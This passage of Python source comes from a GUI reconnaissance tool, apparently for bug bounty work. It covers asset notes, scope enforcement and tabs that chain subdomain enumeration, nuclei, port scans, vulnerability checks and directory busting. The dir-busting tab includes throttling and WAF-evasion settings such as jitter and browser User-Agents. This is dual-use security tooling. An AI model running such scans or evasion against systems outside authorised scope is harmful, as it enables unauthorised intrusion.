            db.execute("UPDATE assets SET scope=? WHERE program=? AND host=?",
                       (scope, program, host))
        return bool(cur.rowcount)

    def _notes_program_name(self):
        """Program for new assets: the selected one, else the loaded scope file's
        name, else 'default'."""
        sel = self.notes_program.get()
        if sel and sel != "All programs":
            return sel
        if self.scope.get("file"):
            return os.path.splitext(os.path.basename(self.scope["file"]))[0]
        return "default"

    def _notes_sync_scope(self, path, entries):
        program = os.path.splitext(os.path.basename(path))[0]
        added = sum(self._notes_upsert(program, e["host"], e["scope"]) for e in entries)
        self._notes_db().commit()
        self._notes_refresh(program=program)
        self.append(self.outputs["scope"],
                    f"[+] Notes: {added} new asset(s) added under program '{program}'\n")

    def _notes_refresh(self, program=None):
        if not hasattr(self, "notes_tree"):
            return
        db = self._notes_db()
        programs = [r[0] for r in db.execute(
            "SELECT DISTINCT program FROM assets ORDER BY program")]
        self.notes_program["values"] = ["All programs"] + programs
        if program:
            self.notes_program.set(program)
        elif self.notes_program.get() not in self.notes_program["values"]:
            self.notes_program.set("All programs")

        sql, args = "SELECT id, program, host, scope, status, notes, updated " \
                    "FROM assets WHERE 1=1", []
        prog = self.notes_program.get()
        if prog != "All programs":
            sql += " AND program=?"
            args.append(prog)
        st = self.notes_status_filter.get()
        if st and st != "all":
            sql += " AND status=?"
            args.append(st)
        needle = self.notes_search.get().strip()
        if needle:
            sql += " AND (host LIKE ? OR tags LIKE ? OR notes LIKE ?)"
            args += [f"%{needle}%"] * 3
        sql += " ORDER BY program, scope, host"

        tree = self.notes_tree
        tree.delete(*tree.get_children())
        show_prog = prog == "All programs" and len(programs) > 1
        for aid, p, host, scope, status, notes, updated in db.execute(sql, args):
            tags = ("out",) if scope == "out" else \
                   ("finding",) if status in ("finding", "reported") else ()
            label = f"{host}   [{p}]" if show_prog else host
            tree.insert("", tk.END, iid=str(aid), tags=tags,
                        values=(label, scope, status, "•" if notes.strip() else "",
                                updated))
        if self._notes_current is not None and tree.exists(str(self._notes_current)):
            tree.selection_set(str(self._notes_current))
            tree.see(str(self._notes_current))

    # Editor --------------------------------------------------------------- #
    def _notes_on_select(self, _event=None):
        sel = self.notes_tree.selection()
        if not sel or int(sel[0]) == self._notes_current:
            return
        self._notes_save()                      # flush the asset we're leaving
        row = self._notes_db().execute(
            "SELECT program, host, scope, status, tags, notes, updated FROM assets "
            "WHERE id=?", (int(sel[0]),)).fetchone()
        if not row:
            return
        program, host, scope, status, tags, notes, updated = row
        self._notes_current = int(sel[0])
        self.notes_title.config(text=f"{host}   ·   {program}   ·   {scope}-scope"
                                if scope in ("in", "out") else f"{host}   ·   {program}")
        self.notes_status.config(state="readonly")
        self.notes_status.set(status)
        self.notes_tags.config(state="normal")
        self.notes_tags.delete(0, tk.END)
        self.notes_tags.insert(0, tags)
        self.notes_text.config(state="normal")
        self.notes_text.delete("1.0", tk.END)
        self.notes_text.insert("1.0", notes)
        self.notes_text.edit_reset()
        self.notes_saved.config(text=f"Last saved {updated}")

    def _notes_schedule_save(self):
        if self._notes_save_job:
            self.master.after_cancel(self._notes_save_job)
        self.notes_saved.config(text="Editing…")
        self._notes_save_job = self.master.after(800, self._notes_save)

    def _notes_save(self):
        if self._notes_save_job:
            self.master.after_cancel(self._notes_save_job)
            self._notes_save_job = None
        if self._notes_current is None:
            return
        db = self._notes_db()
        new = (self.notes_status.get() or "untested", self.notes_tags.get().strip(),
               self.notes_text.get("1.0", "end-1c"))
        old = db.execute("SELECT status, tags, notes FROM assets WHERE id=?",
                         (self._notes_current,)).fetchone()
        if old is None or tuple(old) == new:
            return
        now = self._now()
        db.execute("UPDATE assets SET status=?, tags=?, notes=?, updated=? WHERE id=?",
                   (*new, now, self._notes_current))
        db.commit()
        self.notes_saved.config(text=f"Saved {now}")
        iid = str(self._notes_current)
        if self.notes_tree.exists(iid):
            self.notes_tree.set(iid, "status", new[0])
            self.notes_tree.set(iid, "n", "•" if new[2].strip() else "")
            self.notes_tree.set(iid, "updated", now)

    def _on_close(self):
        """Flush any pending note edit before the window goes away."""
        try:
            self._stop_shots_server()
        except Exception:
            pass
        try:
            self._notes_save()
            if getattr(self, "checklist", None):
                self._cl_save_note()
            if getattr(self, "_notes_conn", None) is not None:
                self._notes_conn.close()
        except Exception:
            pass
        self.master.destroy()

    def _notes_insert_timestamp(self):
        if self._notes_current is None:
            return
        self.notes_text.insert(tk.INSERT, f"[{self._now()}] ")
        self.notes_text.focus_set()
        self._notes_schedule_save()

    def _notes_clear_editor(self):
        self._notes_current = None
        self.notes_title.config(text="Select an asset")
        self.notes_status.set("")
        self.notes_status.config(state="disabled")
        self.notes_tags.delete(0, tk.END)
        self.notes_tags.config(state="disabled")
        self.notes_text.delete("1.0", tk.END)
        self.notes_text.config(state="disabled")
        self.notes_saved.config(text="")

    # Actions -------------------------------------------------------------- #
    def _notes_add_dialog(self):
        win = tk.Toplevel(self.master)
        win.title("Add asset")
        win.configure(bg=THEMES[self.theme_name]["bg"])
        win.transient(self.master)
        frm = ttk.Frame(win, padding=12)
        frm.pack(fill="both", expand=True)
        frm.columnconfigure(1, weight=1)
        ttk.Label(frm, text="Program:").grid(row=0, column=0, sticky="w")
        prog = ttk.Combobox(frm, width=30,
                            values=[v for v in self.notes_program["values"]
                                    if v != "All programs"])
        prog.set(self._notes_program_name())
        prog.grid(row=0, column=1, sticky="ew", pady=3)
        ttk.Label(frm, text="Assets (one per line —\nhost, wildcard, URL or IP):"
                  ).grid(row=1, column=0, sticky="nw")
        box = tk.Text(frm, width=44, height=8, font=("Courier New", 10))
        t = THEMES[self.theme_name]
        box.configure(bg=t["text_bg"], fg=t["text_fg"], insertbackground=t["text_fg"])
        box.grid(row=1, column=1, sticky="nsew", pady=3)
        box.focus_set()

        def _add():
            program = prog.get().strip() or "default"
            hosts = [h.strip().lower() for h in box.get("1.0", tk.END).splitlines()
                     if h.strip()]
            added = 0
            for h in hosts:
                bare = re.sub(r'^https?://', '', h).split("/")[0]
                scope = "manual"
                if self.scope["in_pats"]:
                    scope = "in" if self.in_scope(bare.split(":")[0].lstrip("*.")) \
                        else "out"
                added += self._notes_upsert(program, bare, scope)
            self._notes_db().commit()
            win.destroy()
            self._notes_refresh(program=program)
            self.update_status(f"Notes: added {added} asset(s) to '{program}'")

        ttk.Button(frm, text="Add", command=_add).grid(row=2, column=1, sticky="e",
                                                       pady=(8, 0))

    def _notes_import_discovered(self):
        subs = self.state.get("subdomains") or []
        if not subs:
            messagebox.showinfo("Notes", "No discovered subdomains yet — run "
                                         "Subdomains (or One-Stop) first.")
            return
        program = self._notes_program_name()
        added = skipped = 0
        for h in subs:
            if self.scope["in_pats"] and not self.in_scope(h):
                skipped += 1
                continue
            scope = "in" if self.scope["in_pats"] else "manual"
            added += self._notes_upsert(program, h.lower(), scope)
        self._notes_db().commit()
        self._notes_refresh(program=program)
        msg = f"Added {added} new subdomain(s) to '{program}'"
        if skipped:
            msg += f"; skipped {skipped} out-of-scope"
        messagebox.showinfo("Notes", msg + ".")

    def _notes_delete(self):
        if self._notes_current is None:
            return
        host = self.notes_tree.set(str(self._notes_current), "host")
        if not messagebox.askyesno("Notes", f"Delete '{host}' and all its notes?"):
            return
        db = self._notes_db()
        db.execute("DELETE FROM assets WHERE id=?", (self._notes_current,))
        db.commit()
        self._notes_clear_editor()
        self._notes_refresh()

    def _notes_export(self):
        self._notes_save()
        prog = self.notes_program.get()
        path = filedialog.asksaveasfilename(
            title="Export notes", defaultextension=".md",
            initialfile=f"ghostrecon-notes-{prog.replace(' ', '_')}.md",
            filetypes=[("Markdown", "*.md"), ("All files", "*.*")])
        if not path:
            return
        sql, args = ("SELECT program, host, scope, status, tags, notes, updated "
                     "FROM assets"), []
        if prog != "All programs":
            sql += " WHERE program=?"
            args.append(prog)
        sql += " ORDER BY program, scope, host"
        out, last_prog = [f"# GhostRecon notes — {prog}\n",
                          f"_Exported {self._now()}_\n"], None
        for p, host, scope, status, tags, notes, updated in \
                self._notes_db().execute(sql, args):
            if p != last_prog:
                out.append(f"\n## {p}\n")
                last_prog = p
            meta = f"scope: {scope} · status: {status} · updated: {updated}"
            if tags:
                meta += f" · tags: {tags}"
            out.append(f"\n### {host}\n\n{meta}\n")
            if notes.strip():
                out.append(f"\n{notes.rstrip()}\n")
        try:
            with open(path, "w") as f:
                f.write("".join(out))
        except OSError as e:
            messagebox.showerror("Notes", f"Could not write {path}:\n{e}")
            return
        self.update_status(f"Notes exported to {path}")

    # Scope enforcement used by the active stages --------------------------- #
    def in_scope(self, host):
        """True if host is allowed: matches an in-scope pattern and no out pattern.
        With no in-scope patterns loaded, everything is allowed."""
        host = host.lower()
        if not self.scope["in_pats"]:
            return True
        if any(p.match(host) for p in self.scope["out_pats"]):
            return False
        return any(p.match(host) for p in self.scope["in_pats"])

    def scope_filter(self, hosts, widget):
        """Drop out-of-scope hosts when enforcement is on; log what was blocked."""
        if not (getattr(self, "scope_enforce", None) and self.scope_enforce.get()
                and self.scope["in_pats"]):
            return list(hosts)
        kept, blocked = [], []
        for h in hosts:
            bare = re.sub(r'^https?://', '', h, flags=re.I).split("/")[0].split(":")[0]
            (kept if self.in_scope(bare) else blocked).append(h)
        if blocked:
            self.append(widget, f"[scope] Blocked {len(blocked)} out-of-scope target(s): "
                                f"{', '.join(blocked[:8])}{' …' if len(blocked) > 8 else ''}\n")
        return kept

    # ------------------------------------------------------------------ #
    # Tab: One-Stop — run the whole recon pipeline from a single URL.
    # This tab is self-contained: it drives the existing per-stage runners
    # in sequence (they already chain through self.state) and funnels all of
    # their output into its own consolidated log, so the normal recon tabs
    # are never written to and the usual manual workflow is untouched.
    # ------------------------------------------------------------------ #
    # (key, label, default-on). Heavy / intrusive / setup-needing stages
    # default OFF; core recon + quick passive checks default ON.
    ONESHOT_STAGES = [
        ("subdomains",   "Subdomains (subfinder · subfaster · crt.sh · OTX · VT · Shodan)", True),
        ("livehosts",    "Live hosts (httpx)",                      True),
        ("urls",         "URLs, patterns & files (gau · katana · gf · uro)", True),
        ("ports",        "Port scan (naabu / nmap)",                True),
        ("nuclei",       "Vulnerabilities (nuclei)",                True),
        ("js",           "JS analysis (katana · jsluice)",          True),
        ("takeover",     "Subdomain takeover (dnsx · subzy)",       True),
        ("cors",         "CORS misconfig (corsy)",                  True),
        ("crlf",         "CRLF injection (crlfuzz)",                True),
        ("openredirect", "Open redirect (built-in scanner)",        True),
        ("exposure",     "Exposed files (.env · .git · backups)",   True),
        ("screenshots",  "Screenshots (gowitness)",                 False),
        ("dirbust",      "Directory busting (dirb / ffuf)",         False),
        ("params",       "Parameter discovery (arjun)",             False),
        ("bypass",       "403 / 401 bypass",                        False),
        ("nikto",        "Nikto web scan",                          False),
        ("ssrf",         "SSRF (needs a reachable callback)",       False),
    ]

    def _build_oneshot_tab(self):
        tab = ttk.Frame(self.notebook, padding=10)
        self.notebook.add(tab, text="One-Stop")
        tab.columnconfigure(1, weight=1)

        ttk.Label(tab, foreground="#888", wraplength=720,
                  text=("Chains every recon stage from a single target and streams all "
                        "output here. Results also land in results/<target>/. SQLMap, "
                        "LFImap and Dalfox are intentionally excluded — they need "
                        "targeted parameters/request files; run them from the Vulnerabilities pages.")
                  ).grid(row=1, column=0, columnspan=3, sticky="w", pady=(0, 8))

        ttk.Label(tab, text="Target URL / domain:").grid(row=2, column=0, sticky="w", padx=5)
        self.os_target = ttk.Entry(tab, width=55)
        self.os_target._gr_input = True
        self.os_target.grid(row=2, column=1, columnspan=2, sticky="ew", padx=5, pady=4)
        self.os_target.bind("<Return>", lambda e: self.start_oneshot())

        # Stage selection grid
        box = ttk.LabelFrame(tab, text="Stages to run", padding=8)
        box.grid(row=3, column=0, columnspan=3, sticky="ew", padx=4, pady=6)
        self.os_stage_vars = {}
        ncols = 2
        for i, (key, label, default) in enumerate(self.ONESHOT_STAGES):
            var = tk.BooleanVar(value=default)
            self.os_stage_vars[key] = var
            ttk.Checkbutton(box, text=label, variable=var).grid(
                row=i // ncols, column=i % ncols, sticky="w", padx=6, pady=1)
        for c in range(ncols):
            box.columnconfigure(c, weight=1)

        ctl = ttk.Frame(tab)
        ctl.grid(row=4, column=0, columnspan=3, sticky="w", padx=4, pady=(0, 4))
        ttk.Button(ctl, text="Select all",
                   command=lambda: [v.set(True) for v in self.os_stage_vars.values()]
                   ).pack(side="left")
        ttk.Button(ctl, text="Select none",
                   command=lambda: [v.set(False) for v in self.os_stage_vars.values()]
                   ).pack(side="left", padx=6)
        ttk.Button(ctl, text="Defaults", command=self._oneshot_reset_defaults
                   ).pack(side="left", padx=(0, 16))
        ttk.Label(ctl, text="Max hosts/URLs per stage:").pack(side="left")
        self.os_maxhosts = tk.IntVar(value=10)
        ttk.Spinbox(ctl, from_=1, to=500, width=5, textvariable=self.os_maxhosts
                    ).pack(side="left", padx=4)

        # These settings are shared with the Subdomains and Dir Busting pages
        self.os_adv = Advanced(tab)
        self.os_adv.grid(row=5, column=0, columnspan=3, sticky="ew", padx=4)
        subs = ttk.Frame(self.os_adv.body)
        subs.grid(row=0, column=0, sticky="w", pady=2)
        ttk.Checkbutton(subs, text="Also run amass (slow; opt-in)",
                        variable=self._amass_var()).pack(side="left", padx=(0, 16))
        ttk.Checkbutton(subs, text="Recurse into subdomains (settings on Subdomains page)",
                        variable=self._recurse_vars()[0]).pack(side="left")
        extrow = ttk.Frame(self.os_adv.body)
        extrow.grid(row=1, column=0, sticky="w", pady=2)
        ttk.Label(extrow, text="Dir busting extensions:").pack(side="left", padx=(0, 4))
        self._ext_widgets(extrow, hint="e.g. .aspx,.html")
        self.os_adv.track(self._amass_var())
        self.os_adv.track(self._recurse_vars()[0])
        self.os_adv.track(self.db_extensions, self.db_ext_bare, value=lambda:
                          self.db_extensions.get().strip()
                          and (self.db_extensions.get().strip(), self.db_ext_bare.get()))

        self.os_run_btn = ttk.Button(tab, text="▶ Run Full Pipeline",
                                     command=self.start_oneshot)
        self.os_run_btn.grid(row=6, column=0, columnspan=3, sticky="w", padx=4, pady=4)
        self.run_buttons.append(self.os_run_btn)

        self.ro_output = self._make_output(tab)

    def _oneshot_reset_defaults(self):
        for key, _label, default in self.ONESHOT_STAGES:
            self.os_stage_vars[key].set(default)

    # --- Tab: Subdomains -------------------------------------------------- #
    def _build_subdomain_tab(self):
        tab = ttk.Frame(self.notebook, padding=10)
        self.notebook.add(tab, text="Subdomains")

        ttk.Label(tab, text="Domain:").grid(row=0, column=0, sticky="w", padx=5, pady=5)
        self.domain_entry = ttk.Entry(tab, width=45)
        self.domain_entry._gr_input = True
        self.domain_entry.grid(row=0, column=1, sticky="ew", padx=5, pady=5)
        self.domain_entry.bind("<Return>", lambda e: self.start_subdomain_recon())
        tab.columnconfigure(1, weight=1)

        rec_on, rec_depth, rec_max = self._recurse_vars()
        ttk.Checkbutton(tab, text="Recurse: also enumerate found subdomains as roots "
                                  "(finds app.dev.example.com)",
                        variable=rec_on).grid(row=1, column=0, columnspan=3,
                                              sticky="w", padx=5)
        ttk.Checkbutton(tab, text="Also run amass (opt-in: takes several minutes and "
                                  "mostly overlaps subfinder)",
                        variable=self._amass_var()
                        ).grid(row=2, column=0, columnspan=3, sticky="w", padx=5)

        self.sub_adv = Advanced(tab)
        self.sub_adv.grid(row=3, column=0, columnspan=3, sticky="ew", padx=5)
        rec = ttk.Frame(self.sub_adv.body)
        rec.grid(row=0, column=0, sticky="w", pady=2)
        for label, var, high in (("Recursion depth:", rec_depth, 3),
                                 ("Max subdomains per round:", rec_max, 500)):
            ttk.Label(rec, text=label).pack(side="left")
            ttk.Spinbox(rec, from_=1, to=high, width=5, textvariable=var
                        ).pack(side="left", padx=(4, 12))
            self.sub_adv.track(var)
        ttk.Label(rec, text="(~10 s each with subfinder)", foreground="#888"
                  ).pack(side="left")

        btn = ttk.Button(tab, text="Enumerate (subfinder, subfaster, crt.sh, OTX, VT, Shodan)",
                         command=self.start_subdomain_recon)
        btn.grid(row=4, column=0, columnspan=3, sticky="w", padx=5, pady=5)
        self.run_buttons.append(btn)

        self.outputs["sub"] = self._make_output(tab)

    def _ext_widgets(self, parent, hint):
        """Extensions entry + 'bare words' toggle, packed into `parent`. The
        variables are shared, so the Dir Busting page and One-Stop stay in sync."""
        if not hasattr(self, "db_extensions"):
            self.db_extensions = tk.StringVar(value="")
            self.db_ext_bare = tk.BooleanVar(value=True)
        ttk.Entry(parent, textvariable=self.db_extensions, width=30).pack(side="left")
        ttk.Checkbutton(parent, text="Also try bare words",
                        variable=self.db_ext_bare).pack(side="left", padx=(8, 0))
        ttk.Label(parent, text=hint, foreground="#888").pack(side="left", padx=(8, 0))

    @staticmethod
    def _parse_extensions(text):
        """'.aspx, html .asp' -> ['.aspx', '.html', '.asp']. Raises ValueError
        naming the first invalid entry."""
        exts = []
        for e in re.split(r'[\s,;]+', text.strip()):
            if not e:
                continue
            e = e if e.startswith(".") else "." + e
            if not re.match(r'^\.[A-Za-z0-9_.~-]+$', e):
                raise ValueError(e)
            if e not in exts:
                exts.append(e)
        return exts

    def _amass_var(self):
        """Shared opt-in toggle for amass (Subdomains page + One-Stop). Off by default."""
        if not hasattr(self, "use_amass"):
            self.use_amass = tk.BooleanVar(value=False)
        return self.use_amass

    def _recurse_vars(self):
        """Shared recursive-enumeration settings (Subdomains page + One-Stop):
        (enabled, depth, max subdomains enumerated per round)."""
        if not hasattr(self, "sub_recurse"):
            self.sub_recurse = tk.BooleanVar(value=True)
            self.sub_recurse_depth = tk.IntVar(value=2)
            self.sub_recurse_max = tk.IntVar(value=30)
        return self.sub_recurse, self.sub_recurse_depth, self.sub_recurse_max

    # --- Tab: Live Hosts -------------------------------------------------- #
    def _build_livehost_tab(self):
        tab = ttk.Frame(self.notebook, padding=10)
        self.notebook.add(tab, text="Live Hosts")

        ttk.Label(tab, text="Hosts (one per line, or load found subdomains):"
                  ).grid(row=0, column=0, columnspan=3, sticky="w", padx=5, pady=(5, 0))
        self.hosts_input = tk.Text(tab, height=5, wrap=tk.NONE, font=("Courier New", 10))
        self.hosts_input._gr_input = True
        self.hosts_input.grid(row=1, column=0, columnspan=3, sticky="ew", padx=5, pady=5)
        tab.columnconfigure(0, weight=1)

        ttk.Button(tab, text="Load found subdomains",
                   command=lambda: self._load_into(self.hosts_input, "subdomains")
                   ).grid(row=2, column=0, sticky="w", padx=5)
        btn = ttk.Button(tab, text="Probe with httpx",
                         command=self.start_httpx)
        btn.grid(row=3, column=0, sticky="w", padx=5, pady=5)
        self.run_buttons.append(btn)

        self.outputs["live"] = self._make_output(tab)

    # --- Tab: URLs -------------------------------------------------------- #
    def _build_url_tab(self):
        tab = ttk.Frame(self.notebook, padding=10)
        self.notebook.add(tab, text="URLs & Patterns")

        ttk.Label(tab, text="Domain/URL:").grid(row=0, column=0, sticky="w", padx=5, pady=5)
        self.url_entry = ttk.Entry(tab, width=40)
        self.url_entry._gr_input = True
        self.url_entry.grid(row=0, column=1, sticky="ew", padx=5, pady=5)
        self.url_entry.bind("<Return>", lambda e: self.start_url_recon())
        tab.columnconfigure(1, weight=1)

        ttk.Label(tab, text="gf pattern:").grid(row=1, column=0, sticky="w", padx=5)
        self.gf_pattern = ttk.Combobox(
            tab, width=15, state="readonly",
            values=["xss", "ssrf", "lfi", "sqli", "redirect", "rce", "idor", "ssti"])
        self.gf_pattern.set("xss")
        self.gf_pattern.grid(row=1, column=1, sticky="w", padx=5, pady=5)

        self.src_gau = tk.BooleanVar(value=True)
        self.src_wayback = tk.BooleanVar(value=True)
        self.src_katana = tk.BooleanVar(value=True)
        srcframe = ttk.Frame(tab)
        srcframe.grid(row=2, column=0, columnspan=2, sticky="w", padx=5)
        ttk.Checkbutton(srcframe, text="gau", variable=self.src_gau).pack(side="left")
        ttk.Checkbutton(srcframe, text="waybackurls", variable=self.src_wayback).pack(side="left")
        ttk.Checkbutton(srcframe, text="katana", variable=self.src_katana).pack(side="left")

        self.extract_files = tk.BooleanVar(value=True)
        ttk.Checkbutton(tab, text="Extract files:", variable=self.extract_files
                        ).grid(row=3, column=0, sticky="w", padx=5, pady=5)
        self.file_exts_entry = ttk.Entry(tab, width=40)
        self.file_exts_entry.insert(0, DEFAULT_FILE_EXTS)
        self.file_exts_entry.grid(row=3, column=1, columnspan=2, sticky="ew", padx=5, pady=5)

        btn = ttk.Button(tab, text="Discover URLs + filter",
                         command=self.start_url_recon)
        btn.grid(row=4, column=0, columnspan=3, sticky="w", padx=5, pady=5)
        self.run_buttons.append(btn)

        self.outputs["url"] = self._make_output(tab)

    # --- Tab: Ports ------------------------------------------------------- #
    def _build_port_tab(self):
        tab = ttk.Frame(self.notebook, padding=10)
        self.notebook.add(tab, text="Ports")

        ttk.Label(tab, text="Host/IP:").grid(row=0, column=0, sticky="w", padx=5, pady=5)
        self.port_entry = ttk.Entry(tab, width=40)
        self.port_entry._gr_input = True
        self.port_entry.grid(row=0, column=1, sticky="ew", padx=5, pady=5)
        tab.columnconfigure(1, weight=1)

        self.scanner_choice = tk.StringVar(value="naabu")
        opt = ttk.Frame(tab)
        opt.grid(row=1, column=0, columnspan=3, sticky="w", padx=5)
        for text, value in (("naabu (fast)", "naabu"), ("nmap (-sV)", "nmap")):
            ttk.Radiobutton(opt, text=text, variable=self.scanner_choice,
                            value=value).pack(side="left", padx=(0, 12))

        btn = ttk.Button(tab, text="Scan ports", command=self.start_port_scan)
        btn.grid(row=2, column=0, columnspan=3, sticky="w", padx=5, pady=5)
        self.run_buttons.append(btn)

        self.outputs["port"] = self._make_output(tab)

    # --- Tab: Vulnerabilities (nuclei) ----------------------------------- #
    def _build_vuln_tab(self):
        tab = ttk.Frame(self.notebook, padding=10)
        self.notebook.add(tab, text="Nuclei")

        ttk.Label(tab, text="Targets (one per line, or use live hosts):"
                  ).grid(row=0, column=0, columnspan=3, sticky="w", padx=5, pady=(5, 0))
        self.vuln_input = tk.Text(tab, height=5, wrap=tk.NONE, font=("Courier New", 10))
        self.vuln_input._gr_input = True
        self.vuln_input.grid(row=1, column=0, columnspan=3, sticky="ew", padx=5, pady=5)
        tab.columnconfigure(0, weight=1)

        ttk.Button(tab, text="Load live hosts",
                   command=lambda: self._load_into(self.vuln_input, "live_hosts")
                   ).grid(row=2, column=0, sticky="w", padx=5)

        opt = ttk.Frame(tab)
        opt.grid(row=3, column=0, sticky="w", padx=5, pady=(5, 0))
        ttk.Label(opt, text="Severity:").pack(side="left")
        self.severity = ttk.Combobox(
            opt, width=22, state="readonly",
            values=["", "low,medium,high,critical", "medium,high,critical",
                    "high,critical", "critical"])
        self.severity.set("medium,high,critical")
        self.severity.pack(side="left", padx=5)

        btn = ttk.Button(tab, text="Scan with nuclei", command=self.start_nuclei)
        btn.grid(row=4, column=0, sticky="w", padx=5, pady=5)
        self.run_buttons.append(btn)

        self.outputs["vuln"] = self._make_output(tab)

    # --- Tab: Directory busting (dirb + ffuf) ---------------------------- #
    def _build_dirbust_tab(self):
        tab = ttk.Frame(self.notebook, padding=10)
        self.notebook.add(tab, text="Dir Busting")
        tab.columnconfigure(0, weight=1)

        ttk.Label(tab, text="Target URLs (one per line, or use live hosts):"
                  ).grid(row=0, column=0, columnspan=4, sticky="w", padx=5, pady=(5, 0))
        self.dirbust_input = tk.Text(tab, height=3, wrap=tk.NONE, font=("Courier New", 10))
        self.dirbust_input._gr_input = True
        self.dirbust_input.grid(row=1, column=0, columnspan=4, sticky="ew", padx=5, pady=5)

        row2 = ttk.Frame(tab)
        row2.grid(row=2, column=0, columnspan=4, sticky="ew", padx=5)
        ttk.Button(row2, text="Load live hosts",
                   command=self._load_live_urls).pack(side="left")
        self.db_use_dirb = tk.BooleanVar(value=True)
        self.db_use_ffuf = tk.BooleanVar(value=True)
        ttk.Checkbutton(row2, text="dirb", variable=self.db_use_dirb).pack(side="left", padx=(16, 4))
        ttk.Checkbutton(row2, text="ffuf", variable=self.db_use_ffuf).pack(side="left", padx=4)

        # Wordlists
        wl = ttk.LabelFrame(tab, text="Wordlists", padding=6)
        wl.grid(row=3, column=0, columnspan=4, sticky="ew", padx=5, pady=(6, 0))
        wl.columnconfigure(1, weight=1)
        self.dirb_wordlist = tk.StringVar(value=DIRB_WORDLIST)
        self.ffuf_wordlist = tk.StringVar(value=self.best_ffuf_wordlist() or "")
        for r, (label, var) in enumerate((("dirb:", self.dirb_wordlist),
                                          ("ffuf:", self.ffuf_wordlist))):
            ttk.Label(wl, text=label).grid(row=r, column=0, sticky="w")
            ttk.Entry(wl, textvariable=var).grid(row=r, column=1, sticky="ew", padx=4, pady=1)
            ttk.Button(wl, text="Browse…",
                       command=lambda v=var: self._browse_wordlist(v)
                       ).grid(row=r, column=2, pady=1)
        # File extensions appended to every word (IIS/.NET-style sites where
        # pages are e.g. login.aspx, default.html rather than directories)
        ttk.Label(wl, text="Extensions:").grid(row=2, column=0, sticky="w")
        extf = ttk.Frame(wl)
        extf.grid(row=2, column=1, columnspan=2, sticky="ew", padx=4, pady=(3, 1))
        self._ext_widgets(extf, hint="e.g. .aspx,.html")

        self.db_adv = Advanced(tab)
        self.db_adv.grid(row=4, column=0, columnspan=4, sticky="ew", padx=5, pady=(4, 0))
        opts = self.db_adv.body
        opts.columnconfigure(0, weight=1)

        # ffuf filters: checkbox enables the flag, entry holds its value
        flt = ttk.LabelFrame(opts, text="ffuf filters", padding=6)
        flt.grid(row=0, column=0, sticky="ew")
        # -ac, -mc and -fc on the first line, the other filters on the second
        lines = [ttk.Frame(flt), ttk.Frame(flt)]
        for line in lines:
            line.pack(fill="x", pady=1)
        self.ffuf_filters = {}
        specs = [
            ("-ac", "Auto-calibrate (-ac)", None, True),
            ("-mc", "Match codes (-mc)", "200-299,301,302,307,401,403,405,500", True),
            ("-fc", "Filter codes (-fc)", "404", False),
            ("-fs", "Size (-fs)", "", False),
            ("-fw", "Words (-fw)", "", False),
            ("-fl", "Lines (-fl)", "", False),
            ("-fr", "Regex (-fr)", "", False),
        ]
        ttk.Label(lines[1], text="Hide:").pack(side="left", padx=(0, 6))
        for i, (flag, label, default, on) in enumerate(specs):
            line = lines[i > 2]
            var = tk.BooleanVar(value=on)
            ttk.Checkbutton(line, text=label, variable=var).pack(side="left")
            val = None
            if default is not None:
                val = tk.StringVar(value=default)
                wide = flag in ("-mc", "-fr")    # these take whatever room is left
                ttk.Entry(line, textvariable=val, width=12 if wide else 5).pack(
                    side="left", padx=(4, 10), fill="x", expand=wide)
            self.ffuf_filters[flag] = (var, val)
            if val is None:
                self.db_adv.track(var)
            else:   # a value only matters while its box is ticked
                self.db_adv.track(var, val, value=lambda on=var, v=val:
                                  on.get() and v.get().strip())

        # Throttle / evasion
        thr = ttk.LabelFrame(opts, text="Throttle", padding=6)
        thr.grid(row=1, column=0, sticky="ew", pady=(4, 0))
        nums = ttk.Frame(thr)
        nums.pack(fill="x", pady=1)
        ttk.Label(nums, text="Preset:").pack(side="left")
        self.throttle_preset = ttk.Combobox(nums, state="readonly", width=20,
                                            values=list(THROTTLE_PRESETS) + ["Custom"])
        self.throttle_preset.pack(side="left", padx=(4, 12))
        self.throttle_preset.bind("<<ComboboxSelected>>", self._apply_throttle_preset)

        self.db_threads = tk.IntVar()
        self.db_rate = tk.IntVar()
        self.db_jitter = tk.BooleanVar()
        for label, var, low, high in (("Threads:", self.db_threads, 1, 200),
                                      ("Max req/s (0 = no limit):", self.db_rate, 0, 1000)):
            ttk.Label(nums, text=label).pack(side="left")
            ttk.Spinbox(nums, from_=low, to=high, width=5, textvariable=var,
                        command=self._throttle_custom).pack(side="left", padx=(4, 12))
        self.db_browser_ua = tk.BooleanVar(value=True)
        self.db_recursive = tk.BooleanVar(value=False)
        checks = ttk.Frame(thr)
        checks.pack(fill="x")
        ttk.Checkbutton(checks, text="Random delay jitter (ffuf -p 0.1-1.0)",
                        variable=self.db_jitter, command=self._throttle_custom
                        ).grid(row=0, column=0, sticky="w", padx=(0, 12))
        ttk.Checkbutton(checks, text="Browser User-Agent (tool UAs are often WAF-blocked)",
                        variable=self.db_browser_ua).grid(row=0, column=1, sticky="w")
        ttk.Checkbutton(checks, text="Recurse into found dirs (multiplies requests)",
                        variable=self.db_recursive).grid(row=1, column=0, columnspan=2,
                                                         sticky="w")
        self.throttle_preset.set("Polite")
        self._apply_throttle_preset()
        self.db_adv.track(self.db_threads, self.db_rate, self.db_jitter)   # one: the preset
        self.db_adv.track(self.db_browser_ua)
        self.db_adv.track(self.db_recursive)

        btn = ttk.Button(tab, text="Bust directories", command=self.start_dirbust)
        btn.grid(row=5, column=0, sticky="w", padx=5, pady=4)
        self.run_buttons.append(btn)

        # Results (merged dirb + ffuf) above the live log, resizable split
        paned = ttk.PanedWindow(tab, orient=tk.VERTICAL)
        paned.grid(row=10, column=0, columnspan=4, sticky="nsew", padx=5, pady=5)
        tab.grid_rowconfigure(10, weight=1)

        res = ttk.Frame(paned)
        res.columnconfigure(0, weight=1)
        res.rowconfigure(1, weight=1)
        self.dirbust_summary = ttk.Label(res, text="Combined results (dirb + ffuf) — "
                                                   "double-click a row to copy its URL")
        self.dirbust_summary.grid(row=0, column=0, columnspan=2, sticky="w")
        cols = ("url", "status", "size", "found_by")
        self.dirbust_tree = ttk.Treeview(res, columns=cols, show="headings", height=8)
        for col, label, width, stretch in (("url", "URL", 460, True),
                                           ("status", "Status", 70, False),
                                           ("size", "Size", 80, False),
                                           ("found_by", "Found by", 110, False)):
            self.dirbust_tree.heading(col, text=label,
                                      command=lambda c=col: self._sort_dirbust(c, False))
            self.dirbust_tree.column(col, width=width, stretch=stretch,
                                     anchor="w" if col == "url" else "center")
        self.dirbust_tree.grid(row=1, column=0, sticky="nsew")
        tsb = ttk.Scrollbar(res, command=self.dirbust_tree.yview)
        tsb.grid(row=1, column=1, sticky="ns")
